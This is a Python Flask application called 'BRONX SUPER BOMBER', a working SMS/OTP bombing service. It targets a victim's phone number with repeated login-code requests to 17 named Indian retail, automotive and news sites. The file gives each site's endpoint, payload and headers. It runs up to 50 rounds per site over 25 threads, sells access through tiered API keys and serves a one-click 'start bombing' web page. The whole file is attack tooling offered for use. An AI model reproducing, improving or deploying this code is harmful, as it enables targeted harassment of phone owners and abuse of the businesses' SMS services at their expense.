from flask import Flask, request, jsonify
import requests
import json
import time
import uuid
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor, as_completed
import os

app = Flask(__name__)

CREDIT = "@BRONX_ULTRA"
DEVELOPER = "@BRONX_ULTRA"

# ============ 🔐 KEY DATABASE ============
KEYS_DB = {
    "demo1": {
        "expiry": "2099-12-31",
        "type": "Demo",
        "limit": 10,
        "daily_usage": {}
    },
    "primum11": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Premium",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond22": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond33": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    },
    "diamond44": {
        "expiry": (datetime.now() + timedelta(days=30)).strftime('%Y-%m-%d'),
        "type": "Diamond",
        "limit": "unlimited",
        "daily_usage": {}
    }
}

def verify_key(key):
    if not key:
        return {"valid": False, "error": "🔑 API Key required!"}
    if key not in KEYS_DB:
        return {"valid": False, "error": "❌ Invalid API Key!"}
    
    key_data = KEYS_DB[key]
    expiry_date = datetime.strptime(key_data['expiry'], '%Y-%m-%d')
    
    if datetime.now() > expiry_date:
        return {"valid": False, "error": "⏰ Key expired!"}
    
    if key_data['limit'] != "unlimited":
        today = datetime.now().strftime('%Y-%m-%d')
        if today not in key_data['daily_usage']:
            key_data['daily_usage'][today] = 0
        if key_data['daily_usage'][today] >= key_data['limit']:
            return {"valid": False, "error": f"📊 Daily limit ({key_data['limit']}) reached!"}
        key_data['daily_usage'][today] += 1
    
    return {"valid": True, "type": key_data['type']}


# ============ 🚀 ALL APIs (ONLY SUCCESS RESPONSES) ============
def call_api(name, number):
    """Call single API - return only success/fail status"""
    try:
        # Different API configurations
        apis = {
            "ShoppersStop": {
                "url": "https://api-v1.shoppersstop.com/v2/olg/sendOTP",
                "method": "POST",
                "json": {"mobile": number, "type": "SIGNIN_WITH_MOBILE"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
            },
            "Lifestyle": {
                "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP",
                "method": "POST",
                "data": json.dumps({"signInMobile": f"+91{number}"}),
                "headers": {"User-Agent": "Mozilla/5.0", "content-type": "application/json;"}
            },
            "Pantaloons": {
                "url": "https://apigateway.pantaloons.com/common/sendOTP",
                "method": "POST",
                "json": {"brand": "pantaloons", "mobile": number, "mode": "verify", "version": 3.4, "deviceType": "mobile"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
            },
            "CarWale": {
                "url": "https://www.carwale.com/api/user/login/otp-request/",
                "method": "POST",
                "json": {"mobileNo": number, "sourceModule": 14},
                "headers": {"User-Agent": "Mozilla/5.0", "serverdomain": "CarWale", "content-type": "application/json;charset=UTF-8"}
            },
            "Spinny": {
                "url": "https://api.spinny.com/api/c/user/otp-request/v6/",
                "method": "POST",
                "json": {"contact_number": number, "whatsapp": False, "code_len": 4},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "platform": "mweb_android"}
            },
            "Maruti_TrueValue": {
                "url": "https://www.marutisuzukitruevalue.com/app-service/api/v1/authenticate/send/otp",
                "method": "POST",
                "json": {"mobile": number},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
            },
            "AutoCar_India": {
                "url": "https://api.autocarindia.com/send-otp/",
                "method": "POST",
                "json": {"mobile_number": number, "otp_type": "login"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
            },
            "Cars24": {
                "url": "https://auth.cars24.com/oauth2/otp/generate",
                "method": "POST",
                "json": {"flow_token": str(uuid.uuid4()), "method_id": "PHONE_OTP", "identifier": f"+91{number}"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "x-client-id": "client_test"}
            },
            "Hindustan_Times": {
                "url": "https://accounts.hindustantimes.com/v2/mobile/otp",
                "method": "POST",
                "json": {"cellNumber": f"91{number}", "referrer": "ha"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "x-platform": "WEB"}
            },
            "ParkPlus": {
                "url": "https://user-service.parkplus.io/api/v1/user/b2c/otp/send/",
                "method": "POST",
                "json": {"phone_number": number},
                "headers": {"User-Agent": "Mozilla/5.0", "content-type": "application/json;charset=UTF-8", "platform": "web"}
            },
            "CarAndBike": {
                "url": "https://www.carandbike.com/my-account",
                "method": "POST",
                "data": {'_1_LeadForm[mobile]': number},
                "headers": {"User-Agent": "Mozilla/5.0"}
            },
            "Limeroad": {
                "url": "https://www.limeroad.com/auth/resend_otp",
                "method": "POST",
                "json": {"user_id": number, "ruid": str(uuid.uuid4())},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"}
            },
            "BigBasket": {
                "url": "https://www.bigbasket.com/member-tdl/v3/member/otp",
                "method": "POST",
                "json": {"identifier": number, "referrer": "unified_login"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "x-caller": "Monster-SVC"}
            },
            "Zepto": {
                "url": "https://bff-gateway.zepto.com/api/v1/user/customer/send-otp-sms/",
                "method": "POST",
                "json": {"mobileNumber": number, "countryCode": "+91"},
                "headers": {"User-Agent": "Mozilla/5.0", "content-type": "application/json; charset=UTF-8", "platform": "WEB"}
            },
            "Metro_Shoes": {
                "url": "https://cart.metroshoes.net/api/v1/customer/send-otp",
                "method": "POST",
                "data": {'phone': number},
                "headers": {"User-Agent": "Mozilla/5.0"}
            },
            "Asian_Footwears": {
                "url": "https://track-api.asianfootwears.com/api/v1/auth/phone/",
                "method": "GET",
                "params": {'mobile': number, 'platform': 'shiprocket'},
                "headers": {"User-Agent": "Mozilla/5.0"}
            },
            "GoKwik": {
                "url": "https://gkx.gokwik.co/v4/auth/otp/login/trigger",
                "method": "POST",
                "json": {"phone": number, "country": "IN"},
                "headers": {"User-Agent": "Mozilla/5.0", "Content-Type": "application/json", "gk-platform": "shopify"}
            }
        }
        
        config = apis.get(name)
        if not config:
            return None
        
        kwargs = {"headers": config["headers"], "timeout": 10}
        
        if "json" in config:
            kwargs["json"] = config["json"]
        if "data" in config:
            kwargs["data"] = config["data"]
        if "params" in config:
            kwargs["params"] = config["params"]
        
        if config["method"] == "GET":
            r = requests.get(config["url"], **kwargs)
        else:
            r = requests.post(config["url"], **kwargs)
        
        # Only count 200/201 as success
        if r.status_code in [200, 201]:
            return {"success": True, "time": round(r.elapsed.total_seconds() * 1000)}
        else:
            return None  # Failed silently
            
    except:
        return None


@app.after_request
def add_cors(response):
    response.headers['Access-Control-Allow-Origin'] = '*'
    response.headers['Access-Control-Allow-Methods'] = 'GET, OPTIONS'
    response.headers['Access-Control-Allow-Headers'] = 'Content-Type'
    return response


# ============ HOME PAGE ============
@app.route('/')
def home():
    return f'''<!DOCTYPE html>
<html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>BRONX SUPER BOMBER</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}
body{{background:#000a14;color:#d0d8f0;font-family:'Courier New',monospace;min-height:100vh;display:flex;justify-content:center;align-items:center;padding:20px}}
.card{{background:rgba(5,15,35,.95);border:2px solid rgba(255,0,85,.2);border-radius:20px;padding:30px;max-width:600px;width:100%;text-align:center}}
h1{{font-size:24px;background:linear-gradient(90deg,#00ff88,#00d4ff);-webkit-background-clip:text;-webkit-text-fill-color:transparent}}
.box{{background:rgba(0,0,0,.6);border:1px solid rgba(0,255,136,.1);border-radius:12px;padding:15px;margin:12px 0;text-align:left}}
code{{color:#00ff88;font-size:11px;display:block;margin:8px 0;background:rgba(0,0,0,.5);padding:10px;border-radius:8px}}
input{{width:100%;padding:12px;background:rgba(0,0,0,.7);border:1px solid rgba(0,255,136,.2);border-radius:8px;color:#fff;font-size:14px;outline:none;margin:6px 0}}
input:focus{{border-color:#00ff88}}
button{{width:100%;padding:14px;background:linear-gradient(135deg,#00cc66,#009944);color:#fff;border:none;border-radius:10px;font-weight:700;cursor:pointer;font-size:14px;margin:8px 0}}
button:hover{{transform:scale(1.02);box-shadow:0 0 30px rgba(0,255,136,.4)}}
.result{{background:rgba(0,0,0,.7);border:1px solid rgba(0,255,136,.2);border-radius:10px;padding:15px;margin-top:15px;text-align:left;display:none;max-height:500px;overflow:auto}}
.result.show{{display:block}}
pre{{color:#00ff88;font-size:10px;white-space:pre-wrap}}
.loading{{color:#ffb400;animation:blink 1s infinite}}
@keyframes blink{{50%{{opacity:0.5}}}}
</style></head>
<body>
<div class="card">
<h1>💣 BRONX SUPER BOMBER</h1>
<p style="color:#888;font-size:11px;margin:10px 0">17 APIs • Clean Response • No Errors</p>

<div class="box">
<p style="color:#00ff88;font-weight:700">🔑 API Key</p>
<input type="text" id="apiKey" placeholder="Enter your API key...">
</div>

<div class="box">
<p style="color:#00d4ff;font-weight:700">📱 Mobile Number</p>
<input type="number" id="number" placeholder="9876543210">
</div>

<div class="box">
<p style="color:#00ff88;font-weight:700">🔢 Rounds (Per API)</p>
<input type="number" id="counter" value="5" min="1" max="50">
</div>

<button onclick="startBombing()">💣 START SUPER BOMBER</button>

<div class="result" id="result"><pre id="resultData"></pre></div>
<p style="color:#555;font-size:9px;margin-top:15px">{CREDIT} | CLEAN BOMBER</p>
</div>
<script>
async function startBombing(){{
var k=document.getElementById('apiKey').value.trim();if(!k)return alert('API Key required!');
var n=document.getElementById('number').value.trim();if(!n||n.length!=10)return alert('Valid 10 digit number!');
var c=document.getElementById('counter').value||'5';
var d=document.getElementById('result'),p=document.getElementById('resultData');
d.classList.add('show');p.className='loading';
p.textContent='💣 STARTING SUPER BOMBER...\\n\\n📱 Target: '+n+'\\n🔄 Rounds: '+c+'\\n📡 APIs: 17\\n\\n⏳ Bombing in progress...';
try{{
var r=await fetch('/bronx?key='+encodeURIComponent(k)+'&number='+n+'&counter='+c);
var j=await r.json();p.className='';p.style.color='#00ff88';p.textContent=JSON.stringify(j,null,2)
}}catch(e){{p.className='';p.style.color='#ff3366';p.textContent='Error: '+e.message}}
}}
</script>
</body></html>'''


# ============ 💣 MAIN BOMBER - CLEAN RESPONSE ============
@app.route('/bronx')
def bronx_bomber():
    key = request.args.get('key', '').strip()
    
    key_check = verify_key(key)
    if not key_check['valid']:
        return jsonify({"success": False, "error": key_check['error'], "credit": CREDIT}), 401
    
    number = request.args.get('number', '').strip()
    counter = request.args.get('counter', '5').strip()
    
    if not number or not number.isdigit() or len(number) != 10:
        return jsonify({"success": False, "error": "Valid 10 digit number required!", "credit": CREDIT}), 400
    
    try:
        counter = max(1, min(int(counter), 50))
    except:
        counter = 5
    
    start_time = time.time()
    
    api_names = [
        "ShoppersStop", "Lifestyle", "Pantaloons", "CarWale", "Spinny",
        "Maruti_TrueValue", "AutoCar_India", "Cars24", "Hindustan_Times",
        "ParkPlus", "CarAndBike", "Limeroad", "BigBasket", "Zepto",
        "Metro_Shoes", "Asian_Footwears", "GoKwik"
    ]
    
    # Results - only working APIs
    working_apis = []
    failed_count = 0
    total_requests = 0
    api_speed = {}
    
    # Run all APIs for each round
    all_tasks = []
    for round_num in range(counter):
        for api_name in api_names:
            all_tasks.append((round_num + 1, api_name))
    
    total_requests = len(all_tasks)
    
    with ThreadPoolExecutor(max_workers=25) as executor:
        futures = {executor.submit(call_api, name, number): (rnd, name) 
                   for rnd, name in all_tasks}
        
        for future in as_completed(futures):
            round_num, api_name = futures[future]
            try:
                result = future.result(timeout=15)
                if result and result.get('success'):
                    if api_name not in working_apis:
                        working_apis.append(api_name)
                    # Track speed
                    if api_name not in api_speed:
                        api_speed[api_name] = result.get('time', 0)
                else:
                    failed_count += 1
            except:
                failed_count += 1
    
    elapsed = round(time.time() - start_time, 2)
    success_count = total_requests - failed_count
    
    # Average speed
    avg_speed = round(sum(api_speed.values()) / len(api_speed), 2) if api_speed else 0
    
    # Build CLEAN response
    response = {
        "status": "✅ Successfully Working",
        "success": True,
        "target": number,
        "rounds": counter,
        "total_apis": len(api_names),
        "working_apis": len(working_apis),
        "total_requests_sent": total_requests,
        "successful": success_count,
        "failed": failed_count,
        "success_rate": f"{round((success_count/total_requests)*100, 1)}%",
        "speed": {
            "response_time_seconds": elapsed,
            "avg_api_speed_ms": avg_speed,
            "message": f"⚡ Average {avg_speed}ms per API"
        },
        "working_apis_list": sorted(working_apis),
        "credit": CREDIT,
        "by": CREDIT
    }
    
    return jsonify(response)


# ============ HEALTH CHECK ============
@app.route('/health')
def health():
    return jsonify({
        "status": "✅ Online",
        "version": "SUPER BOMBER v2.0",
        "total_apis": 17,
        "endpoint": "/bronx?key=KEY&number=MOBILE&counter=5",
        "credit": CREDIT
    })


@app.errorhandler(404)
def not_found(e):
    return jsonify({"error": "Not found", "home": "/", "credit": CREDIT}), 404


if __name__ == '__main__':
    port = int(os.environ.get('PORT', 10000))
    print(f"💣 BRONX SUPER BOMBER :{port} | 17 APIs | CLEAN MODE")
    app.run(host='0.0.0.0', port=port)
